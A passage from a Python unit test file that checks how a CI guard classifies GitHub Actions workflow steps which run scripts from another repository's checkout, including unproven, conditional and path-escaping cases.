        self.assertNotEqual("BUDGETED_FULL", decision.status, decision.findings)
        self.assertTrue(
            any("phase validate:" in finding for finding in decision.findings),
            decision.findings,
        )


class ExternalCheckoutTests(_Tree):
    """EXTERNAL-CHECKOUT: a script of another repository's checkout.

    The seam shape: the job checks a harness repository out at the workspace
    root, the judged repository under ``_siblings/``, and runs the harness's
    script and one of its own. Neither path is a file of the revision. The
    first is named as the other repository's; the second is judged as the file
    it is. Every step short of that proof leaves ``UNKNOWN_SCRIPT``.
    """

    REPOSITORY = "acme/node"
    HARNESS = "bash harness/tests/e2e/run_live.sh seam"
    HARNESS_PATH = "harness/tests/e2e/run_live.sh"
    EXTERNAL = (
        "EXTERNAL_CHECKOUT script harness/tests/e2e/run_live.sh belongs to "
        "acme/gate, which this job checks out; it is judged there"
    )
    MISSING = f"UNKNOWN_SCRIPT missing script {HARNESS_PATH}"
    GATE = "repository: acme/gate"
    OWN = "path: _siblings/node"

    def setUp(self) -> None:
        super().setUp()
        bounded_suite(self.root)
        identity = unittest.mock.patch.dict(
            os.environ, {"GITHUB_REPOSITORY": self.REPOSITORY}
        )
        identity.start()
        self.addCleanup(identity.stop)

    @staticmethod
    def checkout(*options: str, condition: str = "") -> str:
        text = "      - uses: actions/checkout@v4\n"
        if condition:
            text += f"        if: {condition}\n"
        if options:
            text += "        with:\n" + "".join(f"          {o}\n" for o in options)
        return text

    @staticmethod
    def run_step(script: str, *extra: str) -> str:
        lines = "".join(f"          {line}\n" for line in script.splitlines())
        return "      - run: |\n" + lines + "".join(f"        {e}\n" for e in extra)

    def seam(self, *steps: str, on: str = "pull_request", before: str = "") -> None:
        write(
            self.root,
            ".github/workflows/seam.yml",
            f"name: Seam\non:\n  {on}:\njobs:\n{before}"
            "  seam:\n    runs-on: ubuntu-latest\n    steps:\n" + "".join(steps),
        )

    def external(self, decision: guard.GuardDecision) -> list[str]:
        return [f for f in decision.findings if f.startswith("EXTERNAL_CHECKOUT")]

    def assert_external(self) -> None:
        decision = judge(self.root)
        self.assertEqual("BOUNDED_FAST", decision.status, decision.findings)
        self.assertEqual(0, decision.exit_code)
        self.assertIn(self.EXTERNAL, decision.findings)
        # It is reported, never counted as a selection of this repository.
        self.assertEqual("bounded:1", decision.selected_suite)

    def assert_missing(self, finding: str = MISSING) -> None:
        decision = judge(self.root)
        self.assert_refused(decision, finding)
        self.assertEqual([], self.external(decision))

    # -- classified ---------------------------------------------------------

    def test_the_seam_shape_names_the_harness_and_judges_its_own_script(self) -> None:
        write(self.root, "tools/deps/install.sh", "#!/bin/bash\npip install uv\n")
        self.seam(
            self.checkout(self.GATE, "ref: main"),
            self.checkout("repository: acme/peer", "path: _siblings/peer"),
            self.checkout("ref: ${{ github.sha }}", self.OWN),
            self.run_step("bash harness/tests/e2e/run_live.sh revisions"),
            self.run_step("bash _siblings/node/tools/deps/install.sh uv"),
            self.run_step(self.HARNESS),
            self.run_step("bash harness/tests/e2e/run_live.sh verdict"),
        )
        for event in ("pull_request", "merge"):
            with self.subTest(event=event):
                decision = judge(self.root, event=event)
                self.assertEqual("BOUNDED_FAST", decision.status, decision.findings)
                # One fact, however many steps run the script.
                self.assertEqual([self.EXTERNAL], self.external(decision))

    def test_an_external_checkout_at_a_path(self) -> None:
        self.seam(
            self.checkout(),
            self.checkout(self.GATE, "path: ./harness/"),
            self.run_step(self.HARNESS),
        )
        self.assert_external()

    def test_a_working_directory_inside_the_external_checkout(self) -> None:
        self.seam(
            self.checkout(),
            self.checkout(self.GATE, "path: harness"),
            self.run_step("./tests/e2e/run_live.sh", "working-directory: harness"),
        )
        decision = judge(self.root)
        self.assertEqual("BOUNDED_FAST", decision.status, decision.findings)
        self.assertEqual(1, len(self.external(decision)))

    def test_the_judged_repository_by_name_is_not_external(self) -> None:
        for named in ("Acme/Node", "${{ github.repository }}"):
            with self.subTest(repository=named):
                write(self.root, "tools/all.sh", "pytest tests\n")
                self.seam(
                    self.checkout(self.GATE),
                    self.checkout(f"repository: {named}", self.OWN),
                    self.run_step("bash _siblings/node/tools/all.sh"),
                )
                decision = judge(self.root)
                self.assertEqual("FULL_PYTEST", decision.status, decision.findings)

    def test_an_external_script_alone_is_not_a_test_selection(self) -> None:
        (self.root / ".github/workflows/ci.yml").unlink()
        self.seam(self.checkout(self.GATE), self.run_step(self.HARNESS))
        decision = judge(self.root)
        self.assertEqual("ZERO_TESTS", decision.status, decision.findings)
        self.assertEqual(1, decision.exit_code)

    def test_a_step_that_also_runs_the_whole_suite_still_blocks(self) -> None:
        self.seam(
            self.checkout(self.GATE, "path: harness"),
            self.run_step(self.HARNESS + "\npytest tests"),
        )
        decision = judge(self.root)
        self.assertEqual("FULL_PYTEST", decision.status, decision.findings)
        # The finding that decides the verdict is printed before the note.
        self.assertTrue(decision.findings[-1].startswith("EXTERNAL_CHECKOUT"))

    # -- not proven: still UNKNOWN_SCRIPT -----------------------------------

    def test_unproven_checkouts_stay_unknown(self) -> None:
        gate_at = "path: harness"
        cases: dict[str, tuple[str, ...]] = {
            "no checkout": (),
            "this repository only": (self.checkout(),),
            "another path": (
                self.checkout(),
                self.checkout(self.GATE, "path: other"),
            ),
            "a path that is only a name prefix": (
                self.checkout(self.GATE, "path: har"),
            ),
            "repository by expression": (
                self.checkout("repository: ${{ inputs.harness }}", gate_at),
            ),
            "repository owner by expression": (
                self.checkout(
                    "repository: ${{ github.repository_owner }}/gate", gate_at
                ),
            ),
            "path by expression": (
                self.checkout(self.GATE, "path: ${{ env.HARNESS }}"),
            ),
            "conditional checkout": (
                self.checkout(self.GATE, gate_at, condition="inputs.live"),
            ),
            "this repository over it": (
                self.checkout(self.GATE),
                self.checkout("path: harness"),
            ),
            "another ref of this repository over it": (
                self.checkout(self.GATE),
                self.checkout("ref: release", gate_at),
            ),
            "this repository at an unread path": (
                self.checkout(self.GATE),
                self.checkout("path: ${{ env.WHERE }}"),
            ),
            "another action": (
                "      - uses: acme/fetch@v1\n        with:\n"
                "          repository: acme/gate\n",
            ),
        }
        for label, steps in cases.items():
            with self.subTest(label):
                self.seam(*steps, self.run_step(self.HARNESS))
                self.assert_missing()

    def test_a_checkout_after_the_step_proves_nothing(self) -> None:
        self.seam(self.run_step(self.HARNESS), self.checkout(self.GATE))
        self.assert_missing()

    def test_a_checkout_in_another_job_proves_nothing(self) -> None:
        self.seam(
            self.checkout(),
            self.run_step(self.HARNESS),
            before="  fetch:\n    steps:\n"
            + self.checkout(self.GATE)
            + self.run_step("echo fetched"),
        )
        self.assert_missing()

    def test_without_an_identity_no_repository_is_another_one(self) -> None:
        os.environ.pop("GITHUB_REPOSITORY")
        self.seam(self.checkout(self.GATE), self.run_step(self.HARNESS))
        self.assert_missing()

    def test_a_missing_file_of_an_own_checkout_stays_unknown(self) -> None:
        self.seam(
            self.checkout(self.GATE),
            self.checkout(self.OWN),
            self.run_step("bash _siblings/node/tools/gone.sh"),
        )
        self.assert_missing(
            "UNKNOWN_SCRIPT missing script _siblings/node/tools/gone.sh"
        )

    def test_an_own_checkout_at_another_ref_is_not_the_revision(self) -> None:
        # The revision has the file, but the step runs the one on `release`.
        write(self.root, "tools/setup.sh", "echo ready\n")
        for ref in ("release", "${{ inputs.ref }}", "${{ github.sha || inputs.ref }}"):
            with self.subTest(ref):
                self.seam(
                    self.checkout(self.GATE),
                    self.checkout(f"ref: {ref}", self.OWN),
                    self.run_step("bash _siblings/node/tools/setup.sh"),
                )
                self.assert_missing(
                    "UNKNOWN_SCRIPT missing script _siblings/node/tools/setup.sh"
                )

    def test_a_path_leaving_the_checkout_stays_refused(self) -> None:
        for token in ("harness/../tests/all.sh", "../harness/run.sh"):
            with self.subTest(token):
                self.seam(
                    self.checkout(self.GATE, "path: harness"),
                    self.run_step(f"bash {token}"),
                )
                self.assert_missing(f"{ESCAPE} {token}")

    def test_a_changed_directory_proves_nothing(self) -> None:
        # `run_all.sh` could be this repository's own, below the directory the
        # step moved to.
        write(self.root, "ci/run_all.sh", "pytest tests\n")
        for script in (
            "cd _siblings/node/ci && bash run_all.sh",
            "pushd _siblings/node/ci\nbash run_all.sh",
            "env -C _siblings/node/ci bash run_all.sh",
            ". ./enter.sh\nbash run_all.sh",
        ):
            with self.subTest(script):
                self.seam(
                    self.checkout(self.GATE),
                    self.checkout(self.OWN),
                    self.run_step(script),
                )
                self.assert_refused(
                    judge(self.root), "UNKNOWN_SCRIPT missing script run_all.sh"
                )

    def test_an_unread_working_directory_proves_nothing(self) -> None:
        self.seam(
            self.checkout(self.GATE),
            self.run_step(self.HARNESS, "working-directory: ${{ matrix.where }}"),
        )
        self.assert_missing()

    def test_the_required_make_phase_has_no_checkouts(self) -> None:
        make_v1_consumer(self.root, self.HARNESS, None)
        self.seam(self.checkout(self.GATE), self.run_step(self.HARNESS))
        self.assert_refused(judge(self.root), self.MISSING)
